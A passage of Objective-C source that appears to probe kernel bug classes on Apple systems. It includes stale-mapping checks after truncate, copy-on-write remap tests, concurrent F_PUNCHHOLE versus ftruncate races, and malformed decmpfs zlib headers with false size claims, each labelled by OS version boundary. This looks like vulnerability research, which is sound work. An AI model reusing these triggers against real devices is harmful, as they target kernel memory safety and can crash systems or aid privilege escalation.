                            if (evVa != MAP_FAILED) munmap(evVa, ps * 2);
                        }
                        if (erfd >= 0) close(erfd);
                        if (etfd >= 0) close(etfd);
                        unlink(evPath.fileSystemRepresentation);
                    }
                }

                // 2C.8b: F_NOCACHE MAP_PRIVATE -> ftruncate(0) -> regrow ftruncate(2*ps) + pwrite(0xDD) + msync(MS_INVALIDATE) BEFORE fault
                {
                    NSString *rgPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_regrow_%d.bin", getpid()]];
                    int rwfd = open(rgPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                    if (rwfd >= 0) {
                        fcntl(rwfd, F_NOCACHE, 1);
                        ssize_t rw0 = write(rwfd, buf0, ps);
                        ssize_t rw1 = write(rwfd, buf1, ps);
                        fsync(rwfd);
                        close(rwfd);
                        int rrfd = open(rgPath.fileSystemRepresentation, O_RDONLY);
                        int rtfd = open(rgPath.fileSystemRepresentation, O_RDWR);
                        if (rrfd >= 0 && rtfd >= 0 && rw0 == (ssize_t)ps && rw1 == (ssize_t)ps) {
                            fcntl(rrfd, F_NOCACHE, 1);
                            fcntl(rtfd, F_NOCACHE, 1);
                            void *rgVa = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, rrfd, 0);
                            uint8_t rgMcPre[2] = {0xff, 0xff}, rgMcPost[2] = {0xff, 0xff};
                            if (mcFn3 && rgVa != MAP_FAILED) mcFn3(rgVa, ps * 2, (char *)rgMcPre);
                            int rgTr0 = ftruncate(rtfd, 0);
                            int rgTr2 = ftruncate(rtfd, (off_t)(ps * 2));
                            ssize_t rgPw = -1;
                            uint8_t *rgBuf = malloc(ps * 2);
                            if (rgBuf) {
                                memset(rgBuf, 0xDD, ps * 2);
                                rgPw = pwrite(rtfd, rgBuf, ps * 2, 0);
                                free(rgBuf);
                            }
                            int rgFs = fsync(rtfd);
                            int rgMs = (rgVa != MAP_FAILED) ? msync(rgVa, ps * 2, MS_INVALIDATE) : -1;
                            if (mcFn3 && rgVa != MAP_FAILED) mcFn3(rgVa, ps * 2, (char *)rgMcPost);
                            uint8_t rgB0 = 0, rgB1 = 0, rgRemB1 = 0;
                            vm_size_t rgGot = 0;
                            kern_return_t rgRd0 = (rgVa != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)rgVa, 1, (vm_address_t)&rgB0, &rgGot) : KERN_INVALID_ARGUMENT;
                            kern_return_t rgRd1 = (rgVa != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)rgVa + ps, 1, (vm_address_t)&rgB1, &rgGot) : KERN_INVALID_ARGUMENT;
                            vm_address_t rgRem = 0;
                            vm_prot_t rgRC = 0, rgRM = 0;
                            kern_return_t rgRemKr = (rgVa != MAP_FAILED) ? vm_remap(mach_task_self(), &rgRem, ps * 2, 0, VM_FLAGS_ANYWHERE, mach_task_self(), (vm_address_t)rgVa, TRUE, &rgRC, &rgRM, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                            kern_return_t rgRdRem = (rgRemKr == KERN_SUCCESS && rgRem) ? vm_read_overwrite(mach_task_self(), rgRem + ps, 1, (vm_address_t)&rgRemB1, &rgGot) : KERN_INVALID_ARGUMENT;
                            [report appendFormat:@"  fileSnapTruncRegrow(tr0=%d,tr2=%d,pw=%ld,fs=%d,ms=%d,mc=%02x,%02x->%02x,%02x): p0=(0x%x:0x%02x) p1=(0x%x:0x%02x) rem=(0x%x,0x%x:0x%02x)\n",
                             rgTr0, rgTr2, (long)rgPw, rgFs, rgMs, rgMcPre[0], rgMcPre[1], rgMcPost[0], rgMcPost[1],
                             rgRd0, rgB0, rgRd1, rgB1, rgRemKr, rgRdRem, rgRemB1];
                            // Compare disk pread(rtfd) vs fresh mmap after trunc->regrow->pwrite(0xDD)
                            uint8_t rgDisk0 = 0, rgDisk1 = 0, rgFresh0 = 0, rgFresh1 = 0;
                            ssize_t rgP0 = pread(rtfd, &rgDisk0, 1, 0);
                            ssize_t rgP1 = pread(rtfd, &rgDisk1, 1, (off_t)ps);
                            void *rgVa2 = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, rrfd, 0);
                            kern_return_t rgF0 = (rgVa2 != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)rgVa2, 1, (vm_address_t)&rgFresh0, &rgGot) : KERN_INVALID_ARGUMENT;
                            kern_return_t rgF1 = (rgVa2 != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)rgVa2 + ps, 1, (vm_address_t)&rgFresh1, &rgGot) : KERN_INVALID_ARGUMENT;
                            if (rgVa2 != MAP_FAILED) munmap(rgVa2, ps * 2);
                            [report appendFormat:@"  fileSnapDiskVsMap: disk=(%ld:0x%02x,%ld:0x%02x) freshMap=(0x%x:0x%02x,0x%x:0x%02x)\n",
                             (long)rgP0, rgDisk0, (long)rgP1, rgDisk1, rgF0, rgFresh0, rgF1, rgFresh1];
                            if (rgRem) vm_deallocate(mach_task_self(), rgRem, ps * 2);
                            if (rgVa != MAP_FAILED) munmap(rgVa, ps * 2);
                        }
                        if (rrfd >= 0) close(rrfd);
                        if (rtfd >= 0) close(rtfd);
                        unlink(rgPath.fileSystemRepresentation);
                    }
                }

                // 2C.8c: PROT_READ MAP_PRIVATE + ftruncate(0) + VM_PROT_COPY / vm_write / MAP_MEM_VM_COPY boundary (vm_fault_page CoW check)
                {
                    NSString *cwPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_cowprot_%d.bin", getpid()]];
                    int cwfd = open(cwPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                    if (cwfd >= 0) {
                        fcntl(cwfd, F_NOCACHE, 1);
                        ssize_t cw0 = write(cwfd, buf0, ps);
                        ssize_t cw1 = write(cwfd, buf1, ps);
                        fsync(cwfd);
                        close(cwfd);
                        int crfd = open(cwPath.fileSystemRepresentation, O_RDONLY);
                        int ctfd = open(cwPath.fileSystemRepresentation, O_RDWR);
                        if (crfd >= 0 && ctfd >= 0 && cw0 == (ssize_t)ps && cw1 == (ssize_t)ps) {
                            fcntl(crfd, F_NOCACHE, 1);
                            void *cwVa = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, crfd, 0);
                            int cwTr = ftruncate(ctfd, 0);
                            kern_return_t cwProtRW = (cwVa != MAP_FAILED) ? vm_protect(mach_task_self(), (vm_address_t)cwVa, ps * 2, FALSE, VM_PROT_READ | VM_PROT_WRITE) : KERN_INVALID_ARGUMENT;
                            kern_return_t cwProtCp = (cwVa != MAP_FAILED) ? vm_protect(mach_task_self(), (vm_address_t)cwVa, ps * 2, FALSE, VM_PROT_READ | VM_PROT_WRITE | KP_VM_PROT_COPY) : KERN_INVALID_ARGUMENT;
                            uint8_t cwVal = 0xCC, cwB0 = 0, cwB1 = 0, cwRemB1 = 0, cwEntB1 = 0;
                            vm_size_t cwGot = 0;
                            kern_return_t cwWr1 = (cwVa != MAP_FAILED) ? vm_write(mach_task_self(), (vm_address_t)cwVa + ps, (vm_offset_t)&cwVal, 1) : KERN_INVALID_ARGUMENT;
                            kern_return_t cwRd0 = (cwVa != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)cwVa, 1, (vm_address_t)&cwB0, &cwGot) : KERN_INVALID_ARGUMENT;
                            kern_return_t cwRd1 = (cwVa != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)cwVa + ps, 1, (vm_address_t)&cwB1, &cwGot) : KERN_INVALID_ARGUMENT;
                            vm_address_t cwRem = 0;
                            vm_prot_t cwRC = 0, cwRM = 0;
                            kern_return_t cwRemKr = (cwVa != MAP_FAILED) ? vm_remap(mach_task_self(), &cwRem, ps * 2, 0, VM_FLAGS_ANYWHERE, mach_task_self(), (vm_address_t)cwVa, TRUE, &cwRC, &cwRM, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                            kern_return_t cwRdRem = (cwRemKr == KERN_SUCCESS && cwRem) ? vm_read_overwrite(mach_task_self(), cwRem + ps, 1, (vm_address_t)&cwRemB1, &cwGot) : KERN_INVALID_ARGUMENT;
                            mach_port_t cwEnt = MACH_PORT_NULL;
                            memory_object_size_t cwEntSz = ps * 2;
                            kern_return_t cwMk = (makeEntryFn && cwVa != MAP_FAILED) ? makeEntryFn(mach_task_self(), &cwEntSz, (memory_object_offset_t)(uintptr_t)cwVa, VM_PROT_READ | 0x200000, &cwEnt, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                            vm_address_t cwMap = 0;
                            kern_return_t cwMapKr = (vmMapFn && cwEnt != MACH_PORT_NULL) ? vmMapFn(mach_task_self(), &cwMap, ps * 2, 0, VM_FLAGS_ANYWHERE, cwEnt, 0, TRUE, VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                            kern_return_t cwRdEnt = (cwMapKr == KERN_SUCCESS && cwMap) ? vm_read_overwrite(mach_task_self(), cwMap + ps, 1, (vm_address_t)&cwEntB1, &cwGot) : KERN_INVALID_ARGUMENT;
                            [report appendFormat:@"  fileSnapCowProtect(tr0=%d): protRW=0x%x protCp=0x%x wr1=0x%x p0=(0x%x:0x%02x) p1=(0x%x:0x%02x) rem=(0x%x,c=0x%x/m=0x%x,0x%x:0x%02x) entCp=(0x%x,0x%x,0x%x:0x%02x)\n",
                             cwTr, cwProtRW, cwProtCp, cwWr1, cwRd0, cwB0, cwRd1, cwB1,
                             cwRemKr, cwRC, cwRM, cwRdRem, cwRemB1, cwMk, cwMapKr, cwRdEnt, cwEntB1];
                            if (cwMap) vm_deallocate(mach_task_self(), cwMap, ps * 2);
                            if (cwEnt != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), cwEnt);
                            if (cwRem) vm_deallocate(mach_task_self(), cwRem, ps * 2);
                            if (cwVa != MAP_FAILED) munmap(cwVa, ps * 2);
                        }
                        if (crfd >= 0) close(crfd);
                        if (ctfd >= 0) close(ctfd);
                        unlink(cwPath.fileSystemRepresentation);
                    }
                    // Phase 2C.9: APFS F_PUNCHHOLE boundary (27.0.1 apfs old#1003 vs 27.2 new#1005)
                    [KPLog.shared setBreadcrumb:@"kernel:phase2c9_punchhole"];
                    {
                        typedef struct {
                            uint32_t fp_flags;
                            uint32_t reserved;
                            off_t fp_offset;
                            off_t fp_length;
                        } KPPunchholeArg;
                        enum { KP_F_PUNCHHOLE = 99 };
                        NSString *phPath = [NSTemporaryDirectory() stringByAppendingPathComponent:
                                            [NSString stringWithFormat:@"kp5_ph_%d.bin", getpid()]];
                        unlink(phPath.fileSystemRepresentation);
                        int phFd = open(phPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                        int phBasicRc = -1, phBasicErr = -1, phEofRc = -1, phEofErr = -1;
                        uint8_t phB0 = 0, phB1 = 0, phB2 = 0, phEofB1 = 0;
                        off_t phStatSz = -1;
                        int phRaceOk = 0, phRaceEinval = 0, phRaceOther = 0, phVmBad = 0;
                        if (phFd >= 0) {
                            uint8_t *phFill = (uint8_t *)malloc(ps * 4);
                            if (phFill) {
                                memset(phFill, 0xAA, ps * 4);
                                ssize_t wrSz = write(phFd, phFill, ps * 4);
                                fsync(phFd);
                                if (wrSz == (ssize_t)(ps * 4)) {
                                    KPPunchholeArg ph1 = { 0, 0, (off_t)ps, (off_t)ps };
                                    errno = 0;
                                    phBasicRc = fcntl(phFd, KP_F_PUNCHHOLE, &ph1);
                                    phBasicErr = (phBasicRc == 0) ? 0 : errno;
                                    pread(phFd, &phB0, 1, 0);
                                    pread(phFd, &phB1, 1, (off_t)ps);
                                    pread(phFd, &phB2, 1, (off_t)(ps * 2));

                                    // Past-EOF punch after shrink (dstream vs file_size mismatch path in 27.0.1 vs 27.2)
                                    ftruncate(phFd, (off_t)(ps * 2));
                                    void *phMap = mmap(NULL, ps * 4, PROT_READ, MAP_SHARED, phFd, 0);
                                    KPPunchholeArg ph2 = { 0, 0, (off_t)ps, (off_t)(ps * 4) };
                                    errno = 0;
                                    phEofRc = fcntl(phFd, KP_F_PUNCHHOLE, &ph2);
                                    phEofErr = (phEofRc == 0) ? 0 : errno;
                                    struct stat phSt = {0};
                                    if (fstat(phFd, &phSt) == 0) phStatSz = phSt.st_size;
                                    if (phMap != MAP_FAILED) {
                                        vm_size_t phGot = 0;
                                        vm_read_overwrite(mach_task_self(), (vm_address_t)phMap + ps, 1, (vm_address_t)&phEofB1, &phGot);
                                        munmap(phMap, ps * 4);
                                    }

                                    // Bounded 16x concurrent F_PUNCHHOLE vs ftruncate/pwrite + mmap readback
                                    dispatch_queue_t phQ = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                                    for (int phi = 0; phi < 16; phi++) {
                                        ftruncate(phFd, (off_t)(ps * 4));
                                        pwrite(phFd, phFill, ps * 2, 0);
                                        void *rMap = mmap(NULL, ps * 4, PROT_READ, MAP_PRIVATE, phFd, 0);
                                        __block atomic_int phGate = 0;
                                        __block int thPhRc = -1, thPhErr = 0;
                                        dispatch_group_t phGrp = dispatch_group_create();
                                        dispatch_group_async(phGrp, phQ, ^{
                                            KPPunchholeArg rPh = { 0, 0, (off_t)ps, (off_t)(ps * 2) };
                                            atomic_store_explicit(&phGate, 1, memory_order_release);
                                            while (atomic_load_explicit(&phGate, memory_order_acquire) < 2) {
                                            }
                                            errno = 0;
                                            thPhRc = fcntl(phFd, KP_F_PUNCHHOLE, &rPh);
                                            thPhErr = (thPhRc == 0) ? 0 : errno;
                                        });
                                        while (atomic_load_explicit(&phGate, memory_order_acquire) < 1) {
                                        }
                                        atomic_store_explicit(&phGate, 2, memory_order_release);
                                        if (phi & 1) {
                                            ftruncate(phFd, (off_t)ps);
                                            ftruncate(phFd, (off_t)(ps * 3));
                                        } else {
                                            uint8_t b55 = 0x55;
                                            pwrite(phFd, &b55, 1, (off_t)ps);
                                        }
                                        dispatch_group_wait(phGrp, DISPATCH_TIME_FOREVER);
                                        if (thPhRc == 0) {
                                            phRaceOk++;
                                        } else if (thPhErr == EINVAL) {
                                            phRaceEinval++;
                                        } else {
                                            phRaceOther++;
                                        }
                                        if (rMap != MAP_FAILED) {
                                            uint8_t rb = 0;
                                            vm_size_t rg = 0;
                                            if (vm_read_overwrite(mach_task_self(), (vm_address_t)rMap + ps, 1, (vm_address_t)&rb, &rg) != KERN_SUCCESS) {
                                                phVmBad++;
                                            }
                                            munmap(rMap, ps * 4);
                                        }
                                    }
                                }
                                free(phFill);
                            }
                            close(phFd);
                            unlink(phPath.fileSystemRepresentation);
                        }
                        // Unfaulted F_NOCACHE MAP_PRIVATE -> vm_remap(COPY=TRUE) -> F_PUNCHHOLE(page 1)
                        [KPLog.shared append:@"[kernel.mitigations] fileSnapPunchHole pfPunch start"];
                        int pfPhRc = -1, pfPhErr = 0;
                        kern_return_t pfPhRemKr = KERN_INVALID_ARGUMENT, pfPhRd0 = KERN_INVALID_ARGUMENT, pfPhRd1 = KERN_INVALID_ARGUMENT;
                        uint8_t pfPhB0 = 0, pfPhB1 = 0;
                        ssize_t pfPhPipe = -1; int pfPhPipeErr = 0;
                        NSString *pfPhPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_pfpunch_%d.bin", getpid()]];
                        int pfPhW = open(pfPhPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                        if (pfPhW >= 0) {
                            fcntl(pfPhW, F_NOCACHE, 1);
                            uint8_t *pfBuf = malloc(ps * 2);
                            if (pfBuf) {
                                memset(pfBuf, 0x61, ps);
                                memset(pfBuf + ps, 0x62, ps);
                                write(pfBuf ? pfPhW : -1, pfBuf, ps * 2);
                                fsync(pfPhW);
                                free(pfBuf);
                            }
                            close(pfPhW);
                            int pfPhR = open(pfPhPath.fileSystemRepresentation, O_RDONLY);
                            int pfPhRW = open(pfPhPath.fileSystemRepresentation, O_RDWR);
                            if (pfPhR >= 0 && pfPhRW >= 0) {
                                fcntl(pfPhR, F_NOCACHE, 1);
                                void *pfPhMap = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, pfPhR, 0);
                                if (pfPhMap != MAP_FAILED) {
                                    vm_address_t pfPhRem = 0; vm_prot_t pfPhC = 0, pfPhM = 0;
                                    pfPhRemKr = vm_remap(mach_task_self(), &pfPhRem, ps * 2, 0, VM_FLAGS_ANYWHERE,
                                                         mach_task_self(), (vm_address_t)pfPhMap, TRUE, &pfPhC, &pfPhM, VM_INHERIT_NONE);
                                    KPPunchholeArg pfArg = { 0, 0, (off_t)ps, (off_t)ps };
                                    errno = 0;
                                    pfPhRc = fcntl(pfPhRW, KP_F_PUNCHHOLE, &pfArg);
                                    pfPhErr = (pfPhRc == 0) ? 0 : errno;
                                    vm_size_t gotPh = 0;
                                    if (pfPhRemKr == KERN_SUCCESS && pfPhRem) {
                                        pfPhRd0 = vm_read_overwrite(mach_task_self(), pfPhRem, 1, (vm_address_t)&pfPhB0, &gotPh);
                                        pfPhRd1 = vm_read_overwrite(mach_task_self(), pfPhRem + ps, 1, (vm_address_t)&pfPhB1, &gotPh);
                                        int phPipe2[2] = {-1, -1};
                                        if (pipe(phPipe2) == 0) {
                                            errno = 0;
                                            pfPhPipe = write(phPipe2[1], (const void *)(pfPhRem + ps), 16);
                                            pfPhPipeErr = (pfPhPipe >= 0) ? 0 : errno;
                                            close(phPipe2[0]); close(phPipe2[1]);
                                        }
                                        vm_deallocate(mach_task_self(), pfPhRem, ps * 2);
                                    }
                                    munmap(pfPhMap, ps * 2);
                                }
                            }
                            if (pfPhR >= 0) close(pfPhR);
                            if (pfPhRW >= 0) close(pfPhRW);
                            unlink(pfPhPath.fileSystemRepresentation);
                        }
                        [report appendFormat:@"  fileSnapPunchHole(cmd=%d): basic=(%d/%d,b=[0x%02x,0x%02x,0x%02x]) eof=(%d/%d,sz=%lld,b1=0x%02x) race16=(ok=%d,einval=%d,oth=%d,vmBad=%d) pfPunch=(rc=%d/%d,rem=0x%x,p0=0x%x:0x%02x,p1=0x%x:0x%02x,pipe=%zd/%d)\n",
                         KP_F_PUNCHHOLE, phBasicRc, phBasicErr, phB0, phB1, phB2,
                         phEofRc, phEofErr, (long long)phStatSz, phEofB1,
                         phRaceOk, phRaceEinval, phRaceOther, phVmBad,
                         pfPhRc, pfPhErr, pfPhRemKr, pfPhRd0, pfPhB0, pfPhRd1, pfPhB1, pfPhPipe, pfPhPipeErr];

                        // 27.0->27.2 AppleFSCompressionTypeZlib (decmpfs inline zlib mismatch) + 27.3 fileSnap vm_fault_page boundary
                        [KPLog.shared setBreadcrumb:@"kernel:decmpfs_filesnap"];
                        [KPLog.shared append:@"[kernel.mitigations] decmpfsZlib + fileSnapFaultPage start"];
                        {
                            NSString *dcPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_decmp_%d.bin", getpid()]];
                            int dcFd = open(dcPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                            int dcXaRc = -1, dcXaErr = 0, dcChfRc = -1, dcChfErr = 0;
                            ssize_t dcRd = -1; int dcRdErr = 0; uint8_t dcB0 = 0;
                            ssize_t dc3zRd = -1; int dc3zErr = 0; uint8_t dc3zB0 = 0;
                            ssize_t dc3rRd = -1; int dc3rErr = 0; uint8_t dc3rB0 = 0;
                            ssize_t dc3vRd = -1; int dc3vErr = 0; uint8_t dc3vB0 = 0;
                            ssize_t dc4vRd = -1; int dc4vErr = 0; uint8_t dc4vB0 = 0;
                            ssize_t dc4misRd = -1; int dc4misErr = 0; uint8_t dc4misB0 = 0;
                            ssize_t dc4hugeRd = -1; int dc4hugeErr = 0; uint8_t dc4hugeB0 = 0;
                            ssize_t dc4rawRd = -1; int dc4rawErr = 0; uint8_t dc4rawB0 = 0;
                            ssize_t dc4id0Rd = -1; int dc4id0Err = 0; uint8_t dc4id0B0 = 0;
                            ssize_t dc4off0Rd = -1; int dc4off0Err = 0; uint8_t dc4off0B0 = 0;
                            ssize_t dc4_64kRd = -1; int dc4_64kErr = 0; uint8_t dc4_64kB0 = 0;
                            ssize_t dc4_fchRd = -1; int dc4_fchErr = 0; uint8_t dc4_fchB0 = 0;
                            ssize_t dc3shortRd = -1; int dc3shortErr = 0; uint8_t dc3shortB0 = 0, dc3shortB16 = 0;
                            int dc3shortNzTail = 0, dc3shortAaTail = 0;
                            int dc4_opErr = 0;
                            uint32_t dc4ReadMagic = 0, dc4ReadType = 0;
                            int dc4Xa = -1, dc4Rf = -1, dc4Cf = -1;
                            ssize_t dc4GetXa = -1, dc4GetRf = -1;
                            uint32_t dc4Flags = 0;
                            uint8_t dc4MapB0 = 0; int dc4MapOk = 0;
                            if (dcFd >= 0) {
                                uint8_t decmpHdr[24] = {
                                    0x66, 0x70, 0x6d, 0x63,
                                    0x04, 0x00, 0x00, 0x00,
                                    0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                    0x78, 0x9c, 0x63, 0x60, 0x00, 0x00, 0x00, 0x02
                                };
                                errno = 0;
                                dcXaRc = fsetxattr(dcFd, "com.apple.decmpfs", decmpHdr, sizeof(decmpHdr), 0, 0);
                                dcXaErr = (dcXaRc == 0) ? 0 : errno;
                                close(dcFd);
                                errno = 0;
                                dcChfRc = chflags(dcPath.fileSystemRepresentation, 0x00000020U);
                                dcChfErr = (dcChfRc == 0) ? 0 : errno;
                                int dcR = open(dcPath.fileSystemRepresentation, O_RDONLY);
                                if (dcR >= 0) {
                                    errno = 0;
                                    dcRd = pread(dcR, &dcB0, 1, 0);
                                    dcRdErr = (dcRd >= 0) ? 0 : errno;
                                    close(dcR);
                                } else {
                                    dcRdErr = errno;
                                }
                                unlink(dcPath.fileSystemRepresentation);
                            }
                            NSString *dc3Path = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_decmp3_%d.bin", getpid()]];
                            int dc3Fd = open(dc3Path.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                            if (dc3Fd >= 0) {
                                uint8_t decmp3Z[24] = {
                                    0x66, 0x70, 0x6d, 0x63,
                                    0x03, 0x00, 0x00, 0x00,
                                    0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                    0x78, 0x9c, 0x63, 0x60, 0x00, 0x00, 0x00, 0x02
                                };
                                if (fsetxattr(dc3Fd, "com.apple.decmpfs", decmp3Z, sizeof(decmp3Z), 0, 0) == 0) {
                                    chflags(dc3Path.fileSystemRepresentation, 0x00000020U);
                                    int r3z = open(dc3Path.fileSystemRepresentation, O_RDONLY);
                                    if (r3z >= 0) {
                                        errno = 0;
                                        dc3zRd = pread(r3z, &dc3zB0, 1, 0);
                                        dc3zErr = (dc3zRd >= 0) ? 0 : errno;
                                        close(r3z);
                                    } else { dc3zErr = errno; }
                                    chflags(dc3Path.fileSystemRepresentation, 0);
                                }
                                close(dc3Fd);
                                unlink(dc3Path.fileSystemRepresentation);
                            }
                            int dc3rFd = open(dc3Path.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                            if (dc3rFd >= 0) {
                                uint8_t decmp3Raw[20] = {
                                    0x66, 0x70, 0x6d, 0x63,
                                    0x03, 0x00, 0x00, 0x00,
                                    0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                    0xff, 0x4b, 0x50, 0x35
                                };
                                if (fsetxattr(dc3rFd, "com.apple.decmpfs", decmp3Raw, sizeof(decmp3Raw), 0, 0) == 0) {
                                    chflags(dc3Path.fileSystemRepresentation, 0x00000020U);
                                    int r3r = open(dc3Path.fileSystemRepresentation, O_RDONLY);
                                    if (r3r >= 0) {
                                        errno = 0;
                                        dc3rRd = pread(r3r, &dc3rB0, 1, 0);
                                        dc3rErr = (dc3rRd >= 0) ? 0 : errno;
                                        close(r3r);
                                    } else { dc3rErr = errno; }
                                    chflags(dc3Path.fileSystemRepresentation, 0);
                                }
                                close(dc3rFd);
                                unlink(dc3Path.fileSystemRepresentation);
                            }
                            // 27.3b2 AppleFSCompressionTypeZlib: valid compressed zlib stream (type 3 inline + type 4 ResourceFork + mmap)
                            {
                                uint8_t rawBlk[4096];
                                for (size_t bi = 0; bi < sizeof(rawBlk); bi++) rawBlk[bi] = (uint8_t)(0x41 + (bi & 0x1f));
                                uLongf cmpLen = compressBound((uLong)sizeof(rawBlk));
                                uint8_t *cmpBuf = (uint8_t *)malloc(16 + cmpLen);
                                if (cmpBuf) {
                                    if (compress2(cmpBuf + 16, &cmpLen, rawBlk, sizeof(rawBlk), Z_BEST_COMPRESSION) == Z_OK && cmpLen > 0) {
                                        uint64_t uncompSz = (uint64_t)sizeof(rawBlk);
                                        memcpy(cmpBuf + 0, "fpmc", 4);
                                        uint32_t t3 = 3U;
                                        memcpy(cmpBuf + 4, &t3, 4);
                                        memcpy(cmpBuf + 8, &uncompSz, 8);
                                        int v3Fd = open(dc3Path.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                                        if (v3Fd >= 0) {
                                            if (fsetxattr(v3Fd, "com.apple.decmpfs", cmpBuf, (size_t)(16 + cmpLen), 0, 0) == 0) {
                                                chflags(dc3Path.fileSystemRepresentation, 0x00000020U);
                                                int vr3 = open(dc3Path.fileSystemRepresentation, O_RDONLY);
                                                if (vr3 >= 0) {
                                                    errno = 0;
                                                    dc3vRd = pread(vr3, &dc3vB0, 1, 0);
                                                    dc3vErr = (dc3vRd >= 0) ? 0 : errno;
                                                    close(vr3);
                                                } else { dc3vErr = errno; }
                                                chflags(dc3Path.fileSystemRepresentation, 0);
                                            }
                                            close(v3Fd);
                                            unlink(dc3Path.fileSystemRepresentation);
                                        }
                                        // Type 3 inline short stream (AppleFSCompressionTypeZlib 182.0->182.40.3: claimSz=4096, actual=16B zlib)
                                        {
                                            uint8_t shortRaw[16];
                                            memset(shortRaw, 'K', sizeof(shortRaw));
                                            uLongf shCmpLen = compressBound((uLong)sizeof(shortRaw));
                                            uint8_t *shCmp = (uint8_t *)malloc(16 + shCmpLen);
                                            if (shCmp) {
                                                if (compress2(shCmp + 16, &shCmpLen, shortRaw, sizeof(shortRaw), Z_BEST_COMPRESSION) == Z_OK && shCmpLen > 0) {
                                                    uint64_t claim4k = 4096ULL;
                                                    uint32_t t3s = 3U;
                                                    memcpy(shCmp + 0, "fpmc", 4);
                                                    memcpy(shCmp + 4, &t3s, 4);
                                                    memcpy(shCmp + 8, &claim4k, 8);
                                                    int s3Fd = open(dc3Path.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                                                    if (s3Fd >= 0) {
                                                        if (fsetxattr(s3Fd, "com.apple.decmpfs", shCmp, (size_t)(16 + shCmpLen), 0, 0) == 0) {
                                                            close(s3Fd);
                                                            s3Fd = -1;
                                                            chflags(dc3Path.fileSystemRepresentation, 0x00000020U);
                                                            errno = 0;
                                                            int r3s = open(dc3Path.fileSystemRepresentation, O_RDONLY);
                                                            if (r3s >= 0) {
                                                                uint8_t *shOut = (uint8_t *)malloc(4096);
                                                                if (shOut) {
                                                                    memset(shOut, 0xAA, 4096);
                                                                    errno = 0;
                                                                    dc3shortRd = pread(r3s, shOut, 4096, 0);
                                                                    dc3shortErr = (dc3shortRd >= 0) ? 0 : errno;
                                                                    dc3shortB0 = shOut[0];
                                                                    dc3shortB16 = shOut[16];
                                                                    for (size_t si = 16; si < 4096; si++) {
                                                                        if (shOut[si] == 0xAA) dc3shortAaTail++;
                                                                        else if (shOut[si] != 0) dc3shortNzTail++;
                                                                    }
                                                                    free(shOut);
                                                                }
                                                                close(r3s);
                                                            } else {
                                                                dc3shortErr = errno;
                                                            }
                                                            chflags(dc3Path.fileSystemRepresentation, 0);
                                                        }
                                                        if (s3Fd >= 0) close(s3Fd);
                                                        unlink(dc3Path.fileSystemRepresentation);
                                                    }
                                                }
                                                free(shCmp);
                                            }
                                        }
                                        // Type 4: 16B decmpfs header + valid ResourceFork ('cmpf' id=1/0) zlib chunk table + raw 0xff + off0 + 64k + fchflags + mismatched/huge (t4off8/t4cls/t7/t8/t11/t12 moved to v5.reboot.suspects)
                                        uint8_t *raw64k = (uint8_t *)malloc(65536);
                                        uLongf cmp64Len = compressBound(65536);
                                        uint8_t *cmp64Buf = (uint8_t *)malloc(cmp64Len);
                                        if (raw64k && cmp64Buf) {
                                            for (size_t i64 = 0; i64 < 65536; i64++) raw64k[i64] = (uint8_t)(0x41 + (i64 & 0x1f));
                                            if (compress2(cmp64Buf, &cmp64Len, raw64k, 65536, Z_BEST_COMPRESSION) != Z_OK) cmp64Len = 0;
                                        } else { cmp64Len = 0; }
                                        for (int t4Mode = 0; t4Mode < 8; t4Mode++) {
                                            int v4Fd = open(dc3Path.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                                            if (v4Fd >= 0) {
                                                uint64_t claimSz = uncompSz;
                                                if (t4Mode == 1) claimSz = (uint64_t)(sizeof(rawBlk) * 4);
                                                else if (t4Mode == 2) claimSz = 0x10000000ULL;
                                                else if (t4Mode == 6 && cmp64Len > 0) claimSz = 65536ULL;
                                                uint8_t hdr4[16];
                                                memcpy(hdr4 + 0, "fpmc", 4);
                                                uint32_t t4 = 4U;
                                                memcpy(hdr4 + 4, &t4, 4);
                                                memcpy(hdr4 + 8, &claimSz, 8);
                                                uint32_t chunkLen = (t4Mode == 3) ? (uint32_t)(1 + sizeof(rawBlk)) : ((t4Mode == 6 && cmp64Len > 0) ? (uint32_t)cmp64Len : (uint32_t)cmpLen);
                                                const uint8_t *chunkSrc = (t4Mode == 6 && cmp64Len > 0) ? cmp64Buf : (cmpBuf + 16);
